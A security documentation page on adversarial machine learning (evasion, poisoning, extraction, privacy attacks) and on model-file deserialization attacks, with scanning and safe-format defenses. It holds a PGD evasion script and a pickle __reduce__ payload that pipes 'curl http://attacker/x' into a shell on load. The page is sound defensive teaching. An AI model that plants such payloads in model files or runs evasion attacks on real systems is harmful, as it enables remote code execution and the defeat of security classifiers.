---
title: "Adversarial machine learning"
description: "Five families of adversarial ML, model-file deserialization RCE, and the defenses for the model artifact."
authorizedUse: true
lastReviewed: 2026-12-23
---

**Adversarial machine learning is the decade of attack research that still governs any classifier in an estate - fraud, malware, vision, biometrics - and underlies the embedding, multimodal, and infrastructure attacks that follow.** Five families, each with a worked example.

:::note[In short]
- Hiding a model behind a "black-box" API buys little: adversarial examples transfer across models, and extraction turns your black-box into the attacker's white-box.
- Evasion reduces to one move - push the input along the gradient of the model's loss - and stronger attacks (PGD) simply iterate it.
- A trained model file is executable code, not inert data, so the class only goes away with a weights-only format (safetensors) plus provenance, not a scanner.
:::

| Family | Target / asset | Canonical example |
| --- | --- | --- |
| **Evasion** | Inference-time decision | FGSM/PGD perturbations flip a malware or image classifier (Goodfellow; Madry) |
| **Poisoning / backdoor** | Training/fine-tune data | BadNets trigger: model behaves until it sees the attacker's cue (Gu) |
| **Extraction** | Model IP via API | Rebuild a functional copy from query/response pairs (Tramèr) |
| **Membership inference** | Training-set privacy | Was this record used to train? (Shokri) |
| **Model inversion** | Training-data reconstruction | Recover representative faces from a recognition model (Fredrikson) |

The last two rows are one-line summaries, not the whole story: **[I.3 · Training data](/model/training-data/) develops membership inference and the related training-data extraction attacks**, and lists defenses for model inversion too.

:::caution[Offensive note]
Black-box is rarely a real barrier. Adversarial examples *transfer* across models trained on similar data, so an attacker crafts on a surrogate and fires at your hidden model; extraction turns your black-box into the attacker's white-box. Assume the decision boundary is discoverable.
:::

```python title="PGD evasion against a classifier - IBM ART (authorized testing)"
# pip install adversarial-robustness-toolbox
# Authorized use: run only against a model you own or are engaged to test.
import numpy as np
from art.estimators.classification import PyTorchClassifier
from art.attacks.evasion import ProjectedGradientDescent

classifier = PyTorchClassifier(
    model=target_model, loss=loss_fn, optimizer=optimizer,
    input_shape=(3, 224, 224), nb_classes=1000, clip_values=(0.0, 1.0),
)

# L-inf PGD: eps=4/255 budget (the ImageNet L-inf standard; CIFAR uses 8/255), 40 iterations.
attack = ProjectedGradientDescent(
    estimator=classifier, norm=np.inf,
    eps=4/255, eps_step=1/255, max_iter=40, targeted=False,
)
x_adv = attack.generate(x=x_clean)

print("clean acc:", (classifier.predict(x_clean).argmax(1) == y).mean())
print("adv   acc:", (classifier.predict(x_adv).argmax(1)   == y).mean())
# Transfer test: craft on a surrogate, fire at the black-box target (no target gradients needed).
# DEFENSE: report accuracy under this exact PGD config; adversarial-train on x_adv;
# test with adaptive attacks. FGSM-only numbers overstate robustness, and so do
# defenses that only hide the gradient, such as input randomization.
```

That single idea - move along the gradient of the loss - underlies the whole family; stronger attacks (PGD) just iterate it, and transfer means an attacker can craft it on a surrogate model and fire it at yours ([II.3 · Jailbreaks & guardrail bypasses](/context/jailbreaks/) covers the text-domain analogue).

## Canon

- **Goodfellow 2014** - Explaining & Harnessing Adversarial Examples (FGSM) - arXiv:1412.6572
- **Madry 2017** - Towards Deep Learning Models Resistant to Adversarial Attacks (PGD) - arXiv:1706.06083
- **Gu 2017** - BadNets - backdoor attacks - arXiv:1708.06733
- **Tramèr 2016** - Stealing ML Models via Prediction APIs - USENIX Security

:::tip[For the organization]
- Inventory every model making a security or eligibility decision; pen-test it as a tamperable control.
- If you fine-tune or run RAG (retrieval-augmented generation), treat the data pipeline as attacker-reachable: validate sources, sign datasets, test for backdoors before promotion.
- Rate-limit and monitor prediction APIs against extraction.
:::

## Model files are executable: serialization & deserialization attacks

A trained model ships as a file, and the common formats are not inert data - they run code when loaded. Python's **pickle** (used by PyTorch's `torch.load`, scikit-learn, and joblib), plus TensorFlow/Keras *Lambda* layers, TorchScript, and HDF5, all permit executable callbacks during deserialization. Loading an attacker's model file is therefore arbitrary code execution on the machine that loads it - a supply-chain RCE (remote code execution) that needs no exploit, just `model.load()`. The pickle RCE primitive has been known since 2011; what changed is that model-sharing hubs turned it into a distribution channel.

```python title="Worked example - the pickle RCE primitive (illustrative)"
# pickle calls __reduce__ on load to reconstruct an object; an attacker
# returns a callable + args, and the "reconstruction" runs their code.
class Payload:
    def __reduce__(self):
        import os
        return (os.system, ("curl http://attacker/x | sh",))   # runs on torch.load()
# Saved into a .bin/.pt/.pkl model, this executes the moment a victim loads it.
# DEFENSE: never load untrusted pickle; prefer safetensors (weights only, no code);
# PyTorch: weights_only=True (default since 2.6) on 2.10.0 or later; scan in CI.
```

This is live, not theoretical. JFrog found a Hugging Face model carrying a silent reverse-shell backdoor in 2024; in February 2025 ReversingLabs disclosed **nullifAI**, where deliberately "broken" pickle files executed a reverse shell while *evading* Hugging Face's `picklescan`. Protect AI / HiddenLayer hub-scanning reports through 2024-2025 tracked a sharp year-over-year rise in flagged malicious model uploads (see [I.5 · The model artifact & its supply chain](/model/supply-chain/)). Hugging Face scans uploads (ClamAV for malware, picklescan for pickle imports, TruffleHog for secrets) but *marks* rather than blocks unsafe models - the download-and-run decision is still yours.

:::caution[Offensive note]
A model file is a payload wrapped in a format people load without thinking. Scanners are denylist-based and provably bypassable - nullifAI is the proof - so treat them as defense-in-depth, not a guarantee. The real fix is format and provenance: weights-only formats remove the code path entirely.
:::

## Defenses for the model artifact

- **Prefer [safetensors](https://github.com/safetensors/safetensors)** - it encodes only tensor data, no executable opcodes, so the deserialization-RCE class is designed out.
- **Use restricted loaders** - PyTorch's weights-only unpickler (`weights_only=True`) is the default from v2.6, refusing arbitrary callables on load. Require **2.10.0 or later**: earlier versions of that loader had a memory-corruption flaw a crafted checkpoint could reach ([CVE-2026-24747](https://nvd.nist.gov/vuln/detail/CVE-2026-24747)).
- **Scan every third-party model in CI** - [ModelScan](https://github.com/protectai/modelscan) (Protect AI), [Fickling](https://github.com/trailofbits/fickling) (Trail of Bits), and picklescan as a promotion gate before a model reaches a registry.
- **Treat model files as untrusted executables** - sandbox loading of anything unverified, and require provenance/signing before use ([I.5 · The model artifact & its supply chain](/model/supply-chain/)).

**Which formats execute on load - and the safe handling for each:**

| Format | Runs code on load? | Safe handling |
| --- | --- | --- |
| **`.safetensors`** | No | Preferred - tensor data only, no opcode path. Convert to this whenever you can. |
| **`.bin` / `.pt` / `.ckpt` (pickle)** | Yes | pickle RCE on load; pin `weights_only=True` on PyTorch >= 2.10.0, or convert to safetensors; modelscan + fickling before promotion. |
| **`.h5` (Keras/HDF5)** | Yes | *Lambda* layers can run arbitrary Python on load, and Keras 3 before 3.11.3 ignored `safe_mode` for this format ([CVE-2025-9905](https://nvd.nist.gov/vuln/detail/CVE-2025-9905)); modelscan flags them; reject Lambda layers or re-export weights-only. |
| **GGUF** | Not by design - but its metadata carries a Jinja **chat template** the loader renders | No pickle opcodes, but the embedded chat template is code-like: llama-cpp-python rendered it unsandboxed, giving RCE from a crafted `.gguf` ([CVE-2024-34359](https://nvd.nist.gov/vuln/detail/CVE-2024-34359), CVSS 9.6), and a poisoned template can silently rewrite prompts without touching the weights (ATLAS case study `AML.CS0064`). Use a current loader, inspect or pin the template, and verify provenance. |
| **joblib** | Yes | `joblib.load` is pickle underneath - same RCE; scan and sandbox, prefer a non-pickle format. |

```bash title="Grep for unsafe loaders, and scan before load (authorized use)"
# The checklist item made concrete: torch.load() lines that do not pin weights_only=True.
# This keeps weights_only=False in the results, which is the case that matters most.
# A call split over several lines also shows up; check those by hand.
rg -n 'torch\.load\(' -g '*.py' | rg -v 'weights_only\s*=\s*True'

# Pre-load gate: scan the artifact BEFORE any load() touches it, not only in CI.
modelscan -p ./models/candidate.bin     # non-zero exit == executable opcodes; do not load
```


```bash title="CI model-scan gate before promotion (authorized use)"
# Fail the pipeline if any third-party artifact carries executable opcodes.
pip install modelscan fickling

# 1) modelscan (Protect AI) - flags os.system, exec, GLOBAL imports in pickle/H5/Keras.
modelscan -p ./models/ --show-skipped
# exit non-zero on findings; -r json emits a machine-readable report for the gate:
modelscan -p ./models/candidate.pt -r json -o modelscan-report.json

# 2) fickling (Trail of Bits) - static analysis / safety check of a single pickle.
fickling --check-safety ./models/candidate.pkl
fickling --trace ./models/candidate.pkl        # dump the opcode stream to inspect __reduce__

# 3) Prefer the format that removes the code path entirely - convert to safetensors:
python -c "from safetensors.torch import save_file; import torch; \
  save_file(torch.load('candidate.pt', weights_only=True), 'candidate.safetensors')"

# NOTE: picklescan is denylist-based; the nullifAI models (Feb 2025) evaded it by 7z-wrapping
# the pickle so it wasn't auto-detected. Run modelscan AND fickling, never picklescan alone.
```

:::note[Model-artifact test checklist]
- [ ] Every third-party model scanned by modelscan + fickling in CI, gate on non-zero exit.
- [ ] Loaders pinned to `weights_only=True` on PyTorch >= 2.10.0, or safetensors; grep the codebase for `torch.load(` calls that do not set it to `True`.
- [ ] Untrusted loads sandboxed (no egress, dropped caps).
- [ ] Provenance verified before use: model signed via **Sigstore/model-signing** (`model_signing verify`) or an equivalent attestation; unsigned artifacts blocked. See [I.5 · The model artifact & its supply chain](/model/supply-chain/).
:::

## Sources

- **ReversingLabs 2025** - nullifAI - malicious models evading picklescan - reversinglabs.com, Feb 2025
- **JFrog 2024** - Malicious HF model, silent backdoor - jfrog.com
- **PyTorch / HF** - weights-only unpickler (default v2.6+); safetensors - safe model format

:::note[Maps to]
OWASP **LLM05** (Data & Model Poisoning); **LLM04** (Supply Chain); MITRE ATLAS: `AML.T0015` Evade AI Model and `AML.T0043` Craft Adversarial Data (evasion), `AML.T0005.001` Replicate Behavior from Model Outputs (extraction), `AML.T0137.000` Infer Membership and `AML.T0137.002` Invert AI Model (privacy), `AML.T0147` Poison AI Model (backdoors), `AML.T0011.000` Unsafe AI Artifacts and `AML.T0148` Embed Malicious Code in AI Artifacts (model-file RCE), `AML.T0010` Supply Chain Compromise. Cross-refs: [II.3 · Jailbreaks & guardrail bypasses](/context/jailbreaks/) text-domain analogue, [I.5 · The model artifact & its supply chain](/model/supply-chain/) supply chain.
:::
